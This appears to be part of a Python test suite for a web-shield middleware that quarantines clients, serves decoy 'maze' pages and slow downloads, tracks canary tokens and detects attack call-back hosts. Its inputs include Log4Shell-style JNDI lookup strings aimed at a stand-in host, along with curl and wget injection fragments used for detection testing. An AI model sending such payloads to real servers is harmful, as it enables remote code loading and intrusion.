        self.assertEqual(s.stats()["maze"]["refused_cap"], 1)
        self.assertEqual(len(x["body"]), 256)
        self.assertEqual(sum(len(m.get("body", b"")) for m in seen["b"]), 256)
        self.assertEqual(s.stats()["maze"]["active"], 0)
        self.assertEqual(asgi(s, r["prefix"] + row["token"])["status"], 200)

    def test_a_slow_download_ends_the_moment_the_client_is_gone(self):
        s, _, r = engine()
        s._quarantine_ip(IP)
        row = rows("python", True, layer=4)[0]

        async def leave(ctx):
            await asyncio.sleep(1.5)
            ctx["disconnect"].set()

        x = asgi(s, r["prefix"] + row["token"], script=leave)
        self.assertEqual(len(x["body"]), 128, "two pieces, then nothing")
        self.assertEqual(round(x["took"], 1), 1.5, "it does not wait for the next second")
        self.assertEqual((s.stats()["maze"]["active"], x["tasks_left"]), (0, 0))

    def test_a_slow_download_is_given_up_when_the_client_does_not_read(self):
        s, _, r = engine()
        s._quarantine_ip(IP)
        row = rows("python", True, layer=4)[0]

        async def stall(ctx):
            await asyncio.sleep(0.5)
            ctx["stall"] = asyncio.Event()   # from now on the server does not take another piece

        x = asgi(s, r["prefix"] + row["token"], script=stall)
        self.assertEqual(len(x["body"]), 64)
        self.assertEqual(round(x["took"], 1), 6.0, "two seconds after the time limit of four")
        self.assertEqual((s.stats()["maze"]["active"], x["tasks_left"]), (0, 0))

    def test_a_slow_download_is_released_when_the_server_cancels_the_request(self):
        s, _, r = engine()
        s._quarantine_ip(IP)
        row = rows("python", True, layer=4)[0]

        async def cancel(ctx):
            await asyncio.sleep(1.2)
            ctx["task"].cancel()
            try:
                await ctx["task"]
            except asyncio.CancelledError:
                pass
            ctx["task"] = asyncio.sleep(0)

        x = asgi(s, r["prefix"] + row["token"], script=cancel)
        self.assertEqual((s.stats()["maze"]["active"], x["tasks_left"]), (0, 0))

    def test_wsgi_never_writes_a_slow_download(self):
        s, _, r = engine()
        s._quarantine_ip(IP)
        row = rows("python", True, layer=4)[0]
        t0 = time.monotonic()
        x = wsgi(s, r["prefix"] + row["token"])
        self.assertLess(time.monotonic() - t0, 0.5)
        self.assertEqual(x["status"], 200)
        self.assertNotIn("content-disposition", x["headers"])
        want = next(p for p in rows("python", False, layer=4) if p["cur"] == row["cur"])
        self.assertEqual(x["body"].decode(), want["body"], "an ordinary page, the one a link to settings gets")
        self.assertEqual(x["headers"]["content-length"], str(len(want["body"])))
        self.assertEqual(s.stats()["maze"]["active"], 0)
        # decide_request(), for integrations that write the response themselves: the same.
        self.assertIsNone(getattr(get(s, r["prefix"] + row["token"]), "drip", None))
        # With the time for slow downloads set to 0, the ASGI middleware does the same.
        zero, _, r0 = engine(dict(V["section"], limits={"drip_ms": 0}))
        zero._quarantine_ip(IP)
        y = asgi(zero, r0["prefix"] + row["token"])
        self.assertEqual((y["status"], y["took"]), (200, 0.0))
        self.assertNotIn("content-disposition", y["headers"])


SCOPE = {"type": "http", "method": "GET", "query_string": b"", "client": (IP, 1234), "headers": [(b"host", b"app.example.com")]}


def ctx_receive():
    state = {"first": True}

    async def receive():
        if state["first"]:
            state["first"] = False
            return {"type": "http.request", "body": b"", "more_body": False}
        await asyncio.Event().wait()

    return receive


def ctx_send(seen, name):
    seen[name] = []

    async def send(msg):
        seen[name].append(msg)

    return send


# ---- what is reported ------------------------------------------------------------------------------------------------

_rev = [10]


def policy_doc(**policy):
    _rev[0] += 1
    return {"version": f"v{_rev[0]}", "seq": 1000 + _rev[0], "ent": {"plan": "ultra", "features": ["maze", "chain"]}, "policy": dict(policy, rev=_rev[0])}


class TestReports(unittest.TestCase):
    def server(self, **kw):
        kw.setdefault("seed", V["seed"])
        h = RuleServer(**kw)
        self.addCleanup(h.restore)
        h.s._mz_wall = lambda: V["wall"]
        return h

    def sent(self, h, kind=None):
        out = getattr(h, "_seen_events", [])
        while not h.s._q.empty():
            out.append(h.s._q.get_nowait())
        h._seen_events = out
        return [e for e in out if kind is None or e["kind"] == kind]

    def test_a_signed_policy_puts_it_in_force_and_takes_it_away(self):
        h = self.server(maze="on")
        s = h.s
        s.refresh_now()
        self.assertEqual(h.list_headers[0].get("x-shield-caps"), "p2;fleet1;maze1;chain1;usage1;td1")
        self.assertEqual(s.stats()["maze"]["mode"], "off")
        h.doc = policy_doc(maze=V["section"], chain=V["chain"])
        self.assertTrue(s.refresh_now())
        st = s.stats()
        self.assertEqual((st["maze"]["mode"], st["maze"]["templates"], st["chain"]["active"], st["chain"]["suffixes"]), ("on", 18, True, 2))
        self.assertEqual(sorted(st["cloud"]["policy"]["sections"]), ["chain", "maze"])
        link = enter(s, s._maze["prefix"])
        self.assertEqual(get(s, link)[0], 200)
        h.doc = policy_doc(maze=dict(V["section"], words=["Aa"]), chain=V["chain"])
        s.refresh_now()
        self.assertEqual(s.stats()["maze"]["mode"], "off")
        self.assertEqual(s.stats()["cloud"]["policy"]["rejected"], {"maze": "bad_words"})
        self.assertIs(get(s, link), s._forbidden)
        h.doc = policy_doc(maze=V["section"])
        s.refresh_now()
        self.assertEqual((s.stats()["maze"]["mode"], s.stats()["chain"]["active"]), ("on", False))
        h.doc = policy_doc()
        s.refresh_now()
        self.assertEqual(s.stats()["maze"]["mode"], "off")
        self.assertIs(get(s, link), s._forbidden)
        # Unsigned.
        u = self.server(maze="on")
        u.sign = False
        u.doc = policy_doc(maze=V["section"])
        u.s.refresh_now()
        self.assertEqual(u.s.stats()["maze"]["mode"], "off")

    def test_a_step_per_address_in_ten_seconds_and_whole_numbers_in_usage(self):
        h = self.server(maze="on")
        s = h.s
        t = Clock()
        t.s = 5.0
        s._mz_clock = lambda: t.s
        h.doc = policy_doc(maze=V["section"])
        s.refresh_now()
        prefix = s._maze["prefix"]
        link = enter(s, prefix)
        size = sum(len(d[2]) for d in walk(s, prefix, link, 4, t))
        steps = self.sent(h, "maze_step")
        self.assertEqual(len(steps), 1, "one report per address in ten seconds")
        self.assertEqual(steps[0]["ip"], IP)
        d = steps[0]["detail"]
        self.assertEqual(sorted(d), ["b", "layer", "n", "narrow", "orig", "s", "sid"])
        self.assertEqual(d["orig"], V["expect"]["orig"])
        self.assertRegex(d["sid"], r"^[0-9a-f]{8}$")
        self.assertEqual((d["n"], d["layer"], d["s"], d["narrow"]), (1, 1, 0, False))
        everything = json.dumps(self.sent(h))
        self.assertNotIn(prefix, everything)
        self.assertNotIn("NOTICE", everything)
        self.assertNotIn(link[len(prefix):len(prefix) + 20], everything)
        self.assertEqual([(e["ip"], e["layer"], e["requests"]) for e in h.events if e.get("type") == "maze_step"], [(IP, 1, 1)])
        t.s += 61.0
        for _ in range(40):
            get(s, link)
        s._usage_flush()
        u = h.usage[-1]
        self.assertEqual(sorted(u["maze"]), ["bytes", "refused_cap", "served"])
        for k, v in u["maze"].items():
            self.assertTrue(type(v) is int and v >= 0, k)
        self.assertEqual((u["maze"]["served"], u["maze"]["refused_cap"]), (4 + 30, 10), "four pages, then the per-address limit of a minute")
        self.assertGreaterEqual(u["maze"]["bytes"], size)
        n = len(h.usage)
        get(s, "/ordinary", "45.9.9.1")
        s._usage_flush()
        self.assertEqual(len(h.usage), n + 1)
        self.assertNotIn("maze", h.usage[n], "counted once")
        h.doc = policy_doc(maze=dict(V["section"], mode="observe"))
        s.refresh_now()
        s._quarantine_ip(OTHER)
        get(s, prefix + token(s, 2, 0, ip=OTHER), OTHER)
        obs = [e for e in self.sent(h, "maze_step") if e["ip"] == OTHER]
        self.assertEqual(len(obs), 1)
        self.assertEqual(obs[0]["detail"]["mode"], "observe")

    def test_with_the_chain_section_a_returned_canary_says_whom_it_was_given_to(self):
        h = self.server()
        s = h.s
        worker = Shield(seed=V["seed"])  # another process with the same seed, nothing in force
        h.doc = policy_doc(chain=V["chain"])
        s.refresh_now()
        self.assertTrue(s.stats()["chain"]["active"])
        c2 = s.mint_canary(IP, "/.env")
        self.assertEqual(c2, V["expect"]["canary"]["second"]["decoy"])
        get(s, "/api/x", OTHER, headers={"authorization": "Bearer " + c2})
        trip = self.sent(h, "canary_trip")[-1]
        self.assertEqual((trip["ip"], trip["detail"]["orig"], trip["detail"]["kind"]), (OTHER, V["expect"]["orig"], "decoy"))
        # First form, handed out by another worker: no table, no mark — and no guess.
        get(s, "/api/x", "45.9.0.1", headers={"authorization": "Bearer " + worker.mint_canary(IP, "/.env")})
        trip = self.sent(h, "canary_trip")[-1]
        self.assertEqual(trip["ip"], "45.9.0.1")
        self.assertNotIn("orig", trip["detail"])
        self.assertNotIn("kind", trip["detail"])
        get(s, "/api/x", "45.9.0.2", headers={"x-api-key": s.mint_canary(IP, "dlp")})
        trip = self.sent(h, "canary_trip")[-1]
        self.assertEqual((trip["detail"]["orig"], trip["detail"]["kind"]), (V["expect"]["orig"], "dlp"))
        get(s, "/api/x", "45.9.0.3", headers={"authorization": "Bearer " + V["expect"]["canary"]["second"]["maze"]})
        trip = self.sent(h, "canary_trip")[-1]
        self.assertEqual((trip["detail"]["orig"], trip["detail"]["kind"]), (V["expect"]["orig"], "maze"))
        # In a URL, sent by a tool: reported, nobody quarantined. Sent by a browser, or in a cookie: not reported.
        before = s.stats()["quarantine"]["ips"]
        get(s, "/api/x", "45.9.0.4", query="k=" + c2)
        get(s, "/api/x", "45.9.0.5", query="k=" + c2, headers={"sec-fetch-site": "cross-site"})
        get(s, "/api/x", "45.9.0.6", headers={"cookie": "k=" + c2})
        seen = self.sent(h, "canary_seen")
        self.assertEqual([e["ip"] for e in seen], ["45.9.0.4"])
        self.assertEqual((seen[0]["detail"]["orig"], seen[0]["detail"]["kind"], seen[0]["detail"]["where"]), (V["expect"]["orig"], "decoy", "url"))
        self.assertEqual(s.stats()["quarantine"]["ips"], before)
        # The call-back host of an attack request, only where a rule acted.
        get(s, "/.env", "45.9.0.7", query="x=${jndi:ldap://cb.zz-made-up.example/a}")
        get(s, "/ordinary", "45.9.0.8", query="x=${jndi:ldap://cb.zz-made-up.example/a}")
        hit = self.sent(h, "decoy_hit")[-1]
        self.assertEqual(hit["detail"]["cb"], {"h": "cb.zz-made-up.example", "k": "jndi"})
        self.assertEqual([e for e in self.sent(h) if e["ip"] == "45.9.0.8"], [], "an ordinary request is not read for hosts")
        self.assertEqual(s.stats()["chain"]["callbacks"], 1)

    def test_without_the_chain_section_nothing_of_it_is_sent(self):
        for opts in ({}, {"chain": "off"}):
            h = self.server(**opts)
            s = h.s
            h.doc = policy_doc(chain=V["chain"]) if opts else policy_doc()
            s.refresh_now()
            self.assertFalse(s.stats()["chain"]["active"])
            self.assertEqual("chain1" in h.list_headers[0].get("x-shield-caps"), not opts)
            c = s.mint_canary(IP, "/.env")
            self.assertEqual(c, V["expect"]["canary"]["first"]["decoy"])
            get(s, "/api/x", OTHER, headers={"authorization": "Bearer " + c})
            get(s, "/api/x", "45.9.0.4", query="k=" + c)
            get(s, "/.env", "45.9.0.7", query="x=${jndi:ldap://cb.zz-made-up.example/a}")
            for e in self.sent(h):
                for k in ("orig", "cb") + (("kind",) if e["kind"].startswith("canary_") else ()):
                    self.assertNotIn(k, e["detail"])
            self.assertEqual(self.sent(h, "canary_seen"), [])


class TestCallBackReader(unittest.TestCase):
    def test_nothing_in_10000_ordinary_requests(self):
        words = ["api", "v1", "users", "orders", "search", "static", "img", "callback", "oauth", "login", "docs", "curl", "wget", "download", "report",
                 "index.html", "a.b-c.example.com", "jndi", "ldap"]
        values = ["https://partner.example/hook?x=1", "http://127.0.0.1:8080/", "curl example.com", "how to wget a file", "a;b|c", "x=${y}", "${HOME}",
                  "user@example.com", "//cdn.example.net/a.js", "ldap://directory.example.org/dc=example", "jndi:ldap", "a&&b", "`code`", "$(document).ready",
                  "curl -X POST https://api.example.com/v1", "wget%20https://example.org", "redirect to https://example.com/;curl", "oast.example",
                  "zz-oast.example.com"]
        names = ["url", "redirect_uri", "q", "next", "cmd", "callback", "webhook"]
        x = [12345]

        def rnd(n):
            x[0] = (x[0] * 1103515245 + 12345) & 0xFFFFFFFF
            return (x[0] >> 8) % n

        import urllib.parse
        for _ in range(10000):
            path = "".join("/" + words[rnd(len(words))] for _k in range(1 + rnd(4)))
            q = []
            for _k in range(rnd(4)):
                name = names[rnd(7)]
                q.append(name + "=" + (urllib.parse.quote(values[rnd(len(values))], safe="") if rnd(2) else values[rnd(len(values))]))
            self.assertIsNone(callback_host(path, "&".join(q), V["chain"]["oast"]), (path, q))

    def test_a_bounded_cost_on_a_hostile_request(self):
        big = "/" + "${jndi:" * 300
        q = ".zz-oast.example" * 250 + ";curl " + "curl " * 400
        sfx = [f".zz{k}-oast.example" for k in range(64)]
        t0 = time.perf_counter()
        for _ in range(50):
            callback_host(big, q, sfx)
        self.assertLess((time.perf_counter() - t0) / 50, 0.02, "under 20 ms a call on any machine (it is about 0.3 ms)")


if __name__ == "__main__":
    unittest.main()
